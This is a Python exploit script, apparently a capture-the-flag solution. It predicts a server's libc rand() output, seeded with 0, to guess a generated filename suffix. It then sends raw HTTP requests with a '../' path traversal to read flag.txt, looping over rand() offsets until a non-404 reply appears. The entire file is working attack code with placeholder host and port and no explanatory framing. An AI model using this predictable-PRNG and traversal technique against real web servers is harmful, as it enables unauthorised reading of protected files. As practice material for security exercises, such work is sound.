import ctypes, socket

# Load libc
libc = ctypes.CDLL("libc.so.6")
libc.srand.argtypes = [ctypes.c_uint]
libc.rand.restype = ctypes.c_int

def random_hex_c(length):
    return "".join(f"{libc.rand() & 0xff:02x}" for _ in range(length))

host = "IP"
port = PORT

# Seed
libc.srand(0)

def try_skip(skip):
    libc.srand(0)
    # Skip "skip" number of rand() calls
    for _ in range(skip):
        random_hex_c(8)
    # Predict suffix
    hex_suffix = random_hex_c(8)

    request = (
        f"GET /stats/{hex_suffix}_flag.txt/../../../../../flag.txt HTTP/1.1\r\n"
        f"Host: {host}\r\n\r\n"
    )

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(3)  # prevent hanging
        s.connect((host, port))
        s.sendall(request.encode())
        data = b""
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass

    resp = data.decode(errors="ignore")
    return hex_suffix, resp

for skip in range(0, 500):  # adjust range as needed
    suffix, response = try_skip(skip)
    status_line = response.split("\n", 1)[0] if response else "No response"
    print(f"[+] skip={skip}, suffix={suffix}, status={status_line}")

    if response and "404" not in status_line:
        print("\n[!] Success!\n")
        print(response)
        break
